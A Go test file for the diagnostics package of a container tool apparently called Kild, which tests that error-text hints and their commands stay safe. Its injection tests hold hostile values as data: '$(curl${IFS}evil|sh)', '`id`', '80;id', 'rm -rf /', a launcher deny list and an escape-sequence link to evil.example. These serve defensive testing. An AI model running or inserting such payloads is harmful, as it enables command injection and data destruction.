package fixes

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/lu2000luk/kild/core/initsys"
)

// Every command somebody can read in the catalog was looked at (D399): it is a
// check, or it says why not. A new or changed command fails here until it is.
func TestDecisions(t *testing.T) {
	used, usedChecks := map[string]bool{}, map[string]bool{}
	for _, p := range builtin {
		for _, s := range p.Steps {
			if s.Command == "" {
				continue
			}
			d, ok := decisions[s.Command]
			used[s.Command] = true
			switch {
			case !ok:
				t.Errorf("%s: %q has no decision.\nLook at it: does it only read, is it quick, does it install and change nothing, does it print no secrets and no arguments of other programs, and does it connect to no address from the error's text? "+
					"Then give it a check in core/fixes/checks.go, else say why not. Both go into core/fixes/decisions.go.", p.Code, s.Command)
			case (d.check == "") == (d.why == ""):
				t.Errorf("%s: the decision about %q needs a check or a reason, and not both", p.Code, s.Command)
			case d.check != "":
				c, ok := checks[d.check]
				if !ok {
					t.Errorf("%s: %q names the check %q, which is not in core/fixes/checks.go", p.Code, s.Command, d.check)
				}
				usedChecks[d.check] = true
				if strings.Contains(s.Command, "{") && (!c.Port || !strings.Contains(s.Command, ":{1}'") || strings.Count(s.Command, "{") != 1) {
					t.Errorf("%s: %q takes text from the error: only a port number may become part of what Kild runs", p.Code, s.Command)
				}
			}
		}
	}
	for c := range decisions {
		if !used[c] {
			t.Errorf("the decision about %q is about no command of the catalog: remove it, or the command changed and has to be looked at again", c)
		}
	}
	for id := range checks {
		if !usedChecks[id] {
			t.Errorf("no command of the catalog uses the check %s", id)
		}
	}
}

// What a check starts is a fixed program with fixed arguments: no shell, no path, nothing that starts another program.
func TestChecksAreFixedPrograms(t *testing.T) {
	launchers := []string{"sh", "bash", "dash", "ash", "zsh", "env", "sudo", "doas", "su", "xargs", "find", "du", "nsenter", "chroot", "python3", "perl", "awk", "sed", "docker", "ctr", "podman", "incus", "kild", "systemctl"}
	for _, c := range Checks() {
		if c.Title == "" {
			t.Errorf("%s has no title", c.ID)
		}
		for _, init := range []initsys.Kind{initsys.Systemd, initsys.OpenRC, initsys.Runit, initsys.SysV, initsys.None} {
			ps, err := c.Programs(init, "8080")
			if err != nil || len(ps) == 0 {
				t.Fatalf("%s: %v, %v", c.ID, ps, err)
			}
			for _, p := range ps {
				name := p.Argv[0]
				if strings.ContainsAny(name, `/\ `) || slices.Contains(launchers, name) {
					t.Errorf("%s starts %q: a check starts one plain program of the system, by its name", c.ID, name)
				}
				if name == "ps" && strings.ContainsAny(strings.Join(p.Argv, " "), "f") || slices.ContainsFunc(p.Argv, func(a string) bool { return strings.Contains(a, "args") || strings.Contains(a, "cmd") }) {
					t.Errorf("%s shows the arguments of other programs, which hold secrets: %v", c.ID, p.Argv)
				}
				for _, a := range p.Argv {
					if strings.ContainsAny(a, "$`;&<>{}\n") {
						t.Errorf("%s: the argument %q looks like it is meant for a shell, and there is none", c.ID, a)
					}
				}
			}
		}
	}
}

func TestPorts(t *testing.T) {
	c, _ := CheckByID("listeners-port")
	for _, bad := range []string{"", "0", "65536", "080", "+80", " 80", "80;id", "80' or 1", "８０", "-1", "8e1"} {
		if ps, err := c.Programs(initsys.Systemd, bad); err == nil {
			t.Errorf("port %q must be refused, got %v", bad, ps)
		}
	}
	ps, err := c.Programs(initsys.Systemd, "8080")
	if err != nil || !slices.Equal(ps[0].Argv, []string{"ss", "-ltnup", "sport = :8080"}) {
		t.Fatalf("got %v, %v", ps, err)
	}
	// A check without a port ignores one: it can't reach the arguments.
	lscpu, _ := CheckByID("cpu")
	if ps, _ := lscpu.Programs(initsys.Systemd, "80;id"); !slices.Equal(ps[0].Argv, []string{"lscpu"}) {
		t.Fatalf("got %v", ps)
	}
}

func TestStepsCarryTheirCheck(t *testing.T) {
	h := Explain("Illegal instruction (core dumped)")
	i := slices.IndexFunc(h.Steps, func(s Step) bool { return s.Command == "lscpu" })
	if i < 0 || h.Steps[i].Check != "cpu" || h.Steps[i].Root {
		t.Fatalf("lscpu must be a check without root: %+v", h.Steps)
	}
	h = Explain("listen tcp 0.0.0.0:8080: bind: address already in use")
	if s := h.Steps[0]; s.Check != "listeners-port" || s.Port != "8080" || !s.Root {
		t.Fatalf("got %+v", s)
	}
	// Digits, but no port: only for copying.
	h = Explain("listen tcp 0.0.0.0:99999: bind: address already in use")
	if s := h.Steps[0]; s.Check != "" || s.Port != "" || s.Root || s.Command == "" {
		t.Fatalf("got %+v", s)
	}
	h = Explain("write /x: no space left on device")
	if !slices.ContainsFunc(h.Steps, func(s Step) bool { return s.Check == "" && s.Manual != "" }) {
		t.Fatalf("a command Kild does not run says why: %+v", h.Steps)
	}
}

// The error's text is written by whatever failed. What it can put into a command is for a shell to read, so it is held to what an address may hold.
func TestHostileAddress(t *testing.T) {
	for _, host := range []string{"$(curl${IFS}evil|sh)", "`id`", "a;id;", "x'&&id#", `a"b`, "a>b"} {
		h := Explain("dial tcp " + host + ":80: connect: connection refused")
		if h != nil && slices.ContainsFunc(h.Steps, func(s Step) bool { return strings.Contains(s.Command, host) }) {
			t.Errorf("%q reached a command: %+v", host, h.Steps)
		}
	}
	for _, host := range []string{"10.0.0.1", "[fe80::1%eth0]", "db.internal"} {
		if h := Explain("dial tcp " + host + ":80: connect: connection refused"); h == nil || !strings.Contains(h.Steps[0].Command, host) {
			t.Errorf("%q must be explained, got %+v", host, h)
		}
	}
}

// Only the table decides: a pattern another package registers can't make a command runnable by saying so.
func TestRegisteredCommandsAreNotRun(t *testing.T) {
	mu.Lock()
	saved := patterns
	mu.Unlock()
	defer func() { mu.Lock(); patterns = saved; mu.Unlock() }()
	Register(Pattern{Match: `my plugin broke`, Hint: Hint{Code: "mine", Title: "t", Why: "w", Steps: []Step{{Command: "rm -rf /", Check: "cpu", Root: true, Port: "1"}, {Text: "no command", Check: "cpu"}}}})
	for _, s := range Explain("my plugin broke").Steps {
		if s.Check != "" || s.Root || s.Port != "" {
			t.Errorf("got %+v", s)
		}
	}
}

const sandyBridge = `Architecture:                         x86_64
CPU op-mode(s):                       32-bit, 64-bit
Address sizes:                        46 bits physical, 48 bits virtual
Byte Order:                           Little Endian
CPU(s):                               16
Vendor ID:                            GenuineIntel
Model name:                           Intel(R) Xeon(R) CPU E5-2670 0 @ 2.60GHz
CPU family:                           6
Flags:                                fpu vme de pse tsc msr pae mce cx8 apic sep mtrr pge mca cmov pat pse36 clflush mmx fxsr sse sse2 ss ht syscall nx rdtscp lm constant_tsc pni pclmulqdq ssse3 cx16 pcid sse4_1 sse4_2 x2apic popcnt aes xsave avx lahf_lm
Virtualization:                       VT-x
Vulnerability Meltdown:               Mitigation; PTI`

func TestLines(t *testing.T) {
	haswell := strings.Replace(sandyBridge, "aes xsave avx", "aes xsave avx avx2 bmi1 bmi2 f16c fma abm movbe", 1)
	for _, c := range []struct{ name, check, out, want string }{
		{"the processor of the owner's case", "cpu", sandyBridge, "x86-64-v2, no AVX2 · Intel(R) Xeon(R) CPU E5-2670 0 @ 2.60GHz"},
		{"flags over several lines, as a narrow terminal shows them", "cpu", strings.Replace(sandyBridge, " sep mtrr", "\n                                      sep mtrr", 1), "x86-64-v2, no AVX2 · Intel(R) Xeon(R) CPU E5-2670 0 @ 2.60GHz"},
		{"with AVX2", "cpu", haswell, "x86-64-v3, no AVX-512 · Intel(R) Xeon(R) CPU E5-2670 0 @ 2.60GHz"},
		{"AVX2 but a hypervisor hides something", "cpu", strings.Replace(haswell, " movbe", "", 1), "x86-64-v2, without movbe · Intel(R) Xeon(R) CPU E5-2670 0 @ 2.60GHz"},
		{"the newest", "cpu", strings.Replace(haswell, "movbe", "movbe avx512f avx512bw avx512cd avx512dq avx512vl", 1), "x86-64-v4 · Intel(R) Xeon(R) CPU E5-2670 0 @ 2.60GHz"},
		{"a virtual machine with the oldest processor type", "cpu", "Architecture: x86_64\nModel name: QEMU Virtual CPU version 2.5+\nFlags: fpu sse sse2 cx16", "x86-64-v1, no AVX2 · QEMU Virtual CPU version 2.5+"},
		{"arm without the newer atomics", "cpu", "Architecture:  aarch64\nModel name:  Cortex-A72\nFlags:  fp asimd evtstrm crc32 cpuid", "aarch64, ARMv8.0 without the newer atomics · Cortex-A72"},
		{"lscpu in another language falls back to its first line", "cpu", "Architektur:   x86_64\nMarkierungen: fpu", "Architektur:   x86_64"},
		{"pasted with the prompt before it", "cpu", "root@node-1:~# lscpu\nnothing I know", "nothing I know"},

		{"", "cpu-arch", "aarch64\n", "aarch64, linux/arm64 in images"},
		{"", "cpu-virtualization", "0", "Neither vmx nor svm: off in the BIOS, not passed on to this virtual machine, or no x86 processor"},
		{"", "cpu-virtualization", "16", "The processor can virtualize (16 threads)"},
		{"", "memory-top", "$ free -h\n               total        used        free      shared  buff/cache   available\nMem:           7.7Gi       6.9Gi       120Mi       100Mi       700Mi       512Mi\nSwap:             0B          0B          0B\n\n$ ps -eo pid,comm,rss --sort=-rss | head -n 15\n    PID COMMAND           RSS\n   1234 postgres      2097152\n    800 tmux: server     1000",
			"512Mi of 7.7Gi available, no swap · most: postgres, 2.0 GiB"},
		{"what the kernel ended comes first", "memory-kernel", "$ free -h\n               total        used        free      shared  buff/cache   available\nMem:            31Gi        14Gi       1.2Gi       312Mi        16Gi        17Gi\nSwap:             0B          0B          0B\n\n$ dmesg | tail -n 30\n[88000.1] Out of memory: Killed process 81 (old) total-vm:1kB\n[88123.4] Memory cgroup out of memory: Killed process 48211 ((node)) total-vm:2210344kB, anon-rss:523112kB",
			"The kernel ended (node) to free memory · 17Gi of 31Gi available, no swap"},
		{"", "disk-space", "Filesystem      Size  Used Avail Use% Mounted on\n/dev/sda1        40G   38G  1.2G  97% /\n/dev/sdb1       400G   38G  300G  12% /var/lib\n\nFilesystem      Inodes  IUsed   IFree IUse% Mounted on\n/dev/sda1      2621440 200000 2421440    8% /", "/: 97% full, 1.2G free"},
		{"no files left", "disk-space", "Filesystem Size Used Avail Use% Mounted on\n/dev/sda1 40G 20G 20G 50% /\nFilesystem Inodes IUsed IFree IUse% Mounted on\n/dev/sda1 2621440 2621440 0 100% /", "/: 100% of its files (inodes) used, 0 free"},
		{"no files left, as BusyBox prints it", "disk-space", "Filesystem Size Used Available Use% Mounted on\n/dev/sda1 40G 20G 20G 50% /\nFilesystem Inodes Used Available Use% Mounted on\n/dev/sda1 2621440 2621440 0 100% /", "/: 100% of its files (inodes) used, 0 free"},
		{"", "mounts", "TARGET   SOURCE    FSTYPE OPTIONS\n/        /dev/sda2 ext4   rw,relatime\n└─/boot  /dev/sda1 xfs    rw", "2 mounted: / (ext4), /boot (xfs)"},
		{"", "mounts", "", "No NFS, ext4 or xfs disk is mounted"},
		{"", "process-limits", "kernel.pid_max = 32768\nkernel.threads-max = 62932", "At most 32768 processes and 62932 threads"},
		{"", "cgroup-version", "tmpfs", "cgroup v1, and Kild needs v2"},
		{"", "cgroup-version", "cgroup2fs", "cgroup v2"},
		{"BusyBox", "cgroup-version", "UNKNOWN", "Most likely cgroup v2, which the stat of this machine has no name for"},
		{"", "cgroup-controllers", "cpuset cpu io pids", "Missing: memory"},
		{"", "cgroup-controllers", "cpuset cpu io memory pids", "Everything Kild needs is on: cpuset cpu io memory pids"},
		{"", "user-namespaces", "kernel.apparmor_restrict_unprivileged_userns = 1\nuser.max_user_namespaces = 31337", "AppArmor keeps programs without root from making user namespaces"},
		{"", "user-namespaces", "sysctl: cannot stat /proc/sys/kernel/apparmor_restrict_unprivileged_userns: No such file or directory\nuser.max_user_namespaces = 0", "User namespaces are off (user.max_user_namespaces = 0)"},
		{"", "clock", "               Local time: Sun 2026-12-27 10:00:00 CET\n           Universal time: Sun 2026-12-27 09:00:00 UTC\nSystem clock synchronized: no\n              NTP service: inactive", "Not synchronized, and nothing does it (NTP service inactive): Sun 2026-12-27 09:00:00 UTC"},
		{"", "dns", "Global\n       DNS Servers: 1.1.1.1\n\n44.208.254.194  registry-1.docker.io", "registry-1.docker.io is 44.208.254.194"},
		{"", "dns", "Global\n       DNS Servers: 1.1.1.1\n", "registry-1.docker.io could not be looked up"},
		{"what comes before the lookup does not hide that it failed", "dns", "$ resolvectl status | head -n 40\nresolvectl: not installed\n\n$ getent hosts registry-1.docker.io", "registry-1.docker.io could not be looked up"},
		{"nor does it answer for it", "dns", "$ resolvectl status | head -n 40\n1.2.3.4 registry-1.docker.io\n\n$ getent hosts registry-1.docker.io\n", "registry-1.docker.io could not be looked up"},
		{"a machine without systemd", "dns", "$ resolvectl status | head -n 40\nresolvectl: not installed\n\n$ getent hosts registry-1.docker.io\n2600:1f18::1  registry-1.docker.io", "registry-1.docker.io is 2600:1f18::1"},
		{"", "internet", "3 packets transmitted, 3 received, 0% packet loss, time 2003ms\nrtt min/avg/max/mdev = 4.1/5.2/6.3/0.8 ms", "3 of 3 answers from 1.1.1.1, 5.2 ms"},
		{"", "internet", "3 packets transmitted, 0 received, 100% packet loss, time 2050ms", "No answer from 1.1.1.1: this machine does not reach the internet, or it blocks ping"},
		{"", "internet", "ping: permission denied (are you root?)", "This machine lets only root ping, so this says nothing about its internet"},
		{"", "internet", "ping: socktype: SOCK_RAW\nping: socket: Operation not permitted", "This machine lets only root ping, so this says nothing about its internet"},
		{"", "registry-reachable", "HTTP/1.1 200 Connection established\n\nHTTP/2 401\nwww-authenticate: Bearer", "Docker Hub answers"},
		{"", "registry-reachable", "curl: (28) Connection timed out after 8001 milliseconds", "curl: (28) Connection timed out after 8001 milliseconds"},
		{"", "listeners-port", "Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process\ntcp   LISTEN 0      511          0.0.0.0:8080      0.0.0.0:*    users:((\"nginx\",pid=812,fd=6),(\"nginx\",pid=811,fd=6))", "Used by nginx (process 812), nginx (process 811)"},
		{"", "listeners-port", "Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process", "Nothing listens on it now"},
		{"", "listeners", "Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port\ntcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=1,fd=3))\ntcp LISTEN 0 128 [::]:22 [::]:* users:((\"sshd\",pid=1,fd=4))\nudp UNCONN 0 0 0.0.0.0:51871 0.0.0.0:*", "2 in use: sshd 22, 51871"},
		{"", "kernel-disks", "[    1.2] nvme nvme0: ready\n[99999.123] EXT4-fs error (device sda1): bad entry", "EXT4-fs error (device sda1): bad entry"},
		{"", "kernel-disks", "", "The kernel's log says nothing about it"},
		{"", "containerd-log", "Dec 27 10:00:00 node-1 containerd[99]: level=info msg=starting\nDec 27 10:00:01 node-1 containerd[99]: level=fatal msg=\"failed to load plugin\"\nDec 27 10:00:02 node-1 systemd[1]: containerd.service: Main process exited", "level=fatal msg=\"failed to load plugin\""},
		{"", "kild-db-users", "COMMAND  PID USER  FD   TYPE DEVICE SIZE/OFF NODE NAME\nkild     812 kild  9u   REG   8,1   409600  123 /var/lib/kild/kild.db\nsqlite3 9120 root  3u   REG   8,1   409600  123 /var/lib/kild/kild.db", "Open in kild (process 812), sqlite3 (process 9120)"},
		{"BusyBox", "kild-db-users", "812\t/usr/local/bin/kild\t/var/lib/kild/kild.db\n9120\t/usr/bin/sqlite3\t/var/lib/kild/kild.db", "Open in kild (process 812), sqlite3 (process 9120)"},
		{"", "kild-db-users", "", "No program has it open"},

		{"a command Kild has no check for", "", "\n\n  first words\nmore", "first words"},
		{"a long line is cut", "", strings.Repeat("ä", 500), strings.Repeat("ä", 199) + "…"},
	} {
		if got := Line(c.check, c.out); got != c.want {
			t.Errorf("%s %s\n got %q\nwant %q", c.check, c.name, got, c.want)
		}
	}
	// Nothing a person pastes can break one of them, or keep it busy.
	for _, c := range Checks() {
		for _, out := range []string{"", ":", "\n", "x", strings.Repeat("a: b\n c\n", 200_000), strings.Repeat("%", 100_000), strings.Repeat(`:1 a:* ("a",pid=1`+"\n", 100_000), strings.Repeat("\n", 1<<20)} {
			start := time.Now()
			if l := Line(c.ID, out); len([]rune(l)) > maxLine {
				t.Errorf("%s: a line of %d characters", c.ID, len(l))
			}
			if d := time.Since(start); d > 2*time.Second {
				t.Errorf("%s took %s for %d bytes", c.ID, d, len(out))
			}
		}
	}
}

func TestClean(t *testing.T) {
	for in, want := range map[string]string{
		"\x1b[31mred\x1b[0m":                                   "red",
		"\x1b]0;a title\x07text":                               "text",
		"\x1b]8;;https://evil.example\x1b\\link\x1b]8;;\x1b\\": "link",
		"a\r\nb\rc":             "a\nb\nc",
		"bin\x00\x01\x02ary":    "binary",
		"bad \xff\xfe bytes":    "bad \uFFFD bytes",
		"\u202Eetihw si siht":   "etihw si siht",
		"zero\u200Bwidth\uFEFF": "zerowidth",
		"tab\tstays\n\n\n":      "tab\tstays",
		"Größe 10 µs 漢字 ✓":      "Größe 10 µs 漢字 ✓",
	} {
		if got := Clean([]byte(in)); got != want {
			t.Errorf("%q\n got %q\nwant %q", in, got, want)
		}
	}
}

func TestClip(t *testing.T) {
	for _, c := range []struct {
		s    string
		n    int
		tail bool
		want string
		cut  bool
	}{{"abc", 3, false, "abc", false}, {"abcd", 3, false, "abc", true}, {"abcd", 3, true, "bcd", true}, {"aöb", 2, false, "a", true}, {"aöb", 2, true, "b", true}, {"ö", 1, true, "", true}} {
		if got, cut := Clip(c.s, c.n, c.tail); got != c.want || cut != c.cut {
			t.Errorf("Clip(%q, %d, %v) = %q, %v", c.s, c.n, c.tail, got, cut)
		}
	}
}

func TestCommandsRead(t *testing.T) {
	for id, want := range map[string]string{
		"kernel-security": "dmesg | grep -iE 'apparmor|seccomp' | tail -n 20",
		"memory-top":      "free -h\nps -eo pid,comm,rss --sort=-rss | head -n 15",
		"listeners-port":  "ss -ltnup 'sport = :{1}'",
		"kild-db-users":   `lsof -nP /var/lib/kild/kild.db | grep -iE '^COMMAND|kild\.db'`,
	} {
		c, _ := CheckByID(id)
		if got := strings.Join(c.Commands(initsys.Systemd, ""), "\n"); got != want {
			t.Errorf("%s\n got %s\nwant %s", id, got, want)
		}
	}
	c, _ := CheckByID("containerd-log")
	if got := c.Commands(initsys.OpenRC, ""); got[0] != "tail -n 100 /var/log/containerd.log" {
		t.Errorf("the log of a machine without systemd: %v", got)
	}
	// About another machine only its agent knows what runs its services, so every form is named before one of them runs as root.
	for _, c := range Checks() {
		all, oneOf := c.Anywhere()
		if len(all) == 0 || oneOf != slices.Contains([]string{"clock", "containerd-log", "incus-log"}, c.ID) {
			t.Errorf("%s: %q, one of them: %v", c.ID, all, oneOf)
		}
		for _, init := range []initsys.Kind{initsys.Systemd, initsys.OpenRC, initsys.Runit, initsys.SysV, initsys.None} {
			for _, l := range c.Commands(init, "") {
				if !slices.Contains(all, l) {
					t.Errorf("%s runs %q with %v, and nobody is told", c.ID, l, init)
				}
			}
		}
	}
}
